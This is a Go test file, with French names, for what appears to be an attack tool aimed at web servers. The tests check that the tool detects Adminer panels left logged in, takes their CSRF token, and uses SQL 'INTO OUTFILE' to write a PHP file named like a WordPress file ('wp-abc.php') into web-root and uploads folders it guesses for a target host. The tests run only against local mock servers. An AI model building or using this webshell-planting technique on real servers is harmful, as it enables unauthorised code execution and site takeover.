package pma

import (
	"context"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestOuvert(t *testing.T) {
	if !Ouvert([]byte(`<html><title>Adminer</title><a href="?logout">deconnexion</a></html>`)) {
		t.Fatal("page ouverte non reconnue")
	}
	if Ouvert([]byte(`<form><input name="auth[username]"></form>`)) {
		t.Fatal("page de connexion acceptee")
	}
	if Ouvert([]byte(`<html>autre</html>`)) {
		t.Fatal("page etrangere acceptee")
	}
}

func TestEchapperPrepare(t *testing.T) {
	obtenu := echapperPrepare([]byte(`<?php $a='x'; $b="y"; ?>`))
	if !strings.Contains(obtenu, `\'x\'`) {
		t.Fatalf("apostrophes non echappees: %s", obtenu)
	}
	obtenu = echapperPrepare([]byte(`C:\dossier`))
	if !strings.Contains(obtenu, `C:\\dossier`) {
		t.Fatalf("antislash non echappe: %s", obtenu)
	}
}

func TestEcrire(t *testing.T) {
	var recu string
	serveur := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodGet {
			_, _ = w.Write([]byte(`<html>Adminer <input type="hidden" name="token" value="jeton1"></html>`))
			return
		}
		corps, _ := io.ReadAll(r.Body)
		recu = string(corps)
		_, _ = w.Write([]byte(`<div class="message">Query OK</div>`))
	}))
	defer serveur.Close()
	if err := Ecrire(context.Background(), serveur.URL+"/adminer.php", "/var/www/html/", "wp-abc.php", []byte(`<?php echo 'x';`)); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(recu, "INTO+OUTFILE") && !strings.Contains(recu, "INTO%20OUTFILE") && !strings.Contains(recu, "INTO OUTFILE") {
		t.Fatalf("requete sans OUTFILE: %s", recu)
	}
	if !strings.Contains(recu, "token=jeton1") {
		t.Fatalf("jeton absent: %s", recu)
	}
}

func TestEcrireFerme(t *testing.T) {
	serveur := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte(`<form><input name="auth[username]"></form>`))
	}))
	defer serveur.Close()
	if err := Ecrire(context.Background(), serveur.URL+"/adminer.php", "/var/www/html/", "wp-abc.php", []byte("x")); err == nil {
		t.Fatal("adminer ferme accepte")
	}
}

func TestDossiers(t *testing.T) {
	dossiers := Dossiers("lab.exemple.tld")
	if len(dossiers) == 0 {
		t.Fatal("aucun dossier")
	}
	var home, uploads bool
	for _, cible := range dossiers {
		if cible.Url == "" {
			t.Fatalf("cible sans URL: %v", cible)
		}
		if strings.HasPrefix(cible.Absolu, "/home/lab.exemple.tld/") {
			home = true
		}
		if strings.HasSuffix(cible.Absolu, "uploads/") && cible.Url == "/uploads/" {
			uploads = true
		}
	}
	if !home {
		t.Fatalf("dossier personnel absent: %v", dossiers)
	}
	if !uploads {
		t.Fatalf("dossier d'upload absent: %v", dossiers)
	}
}
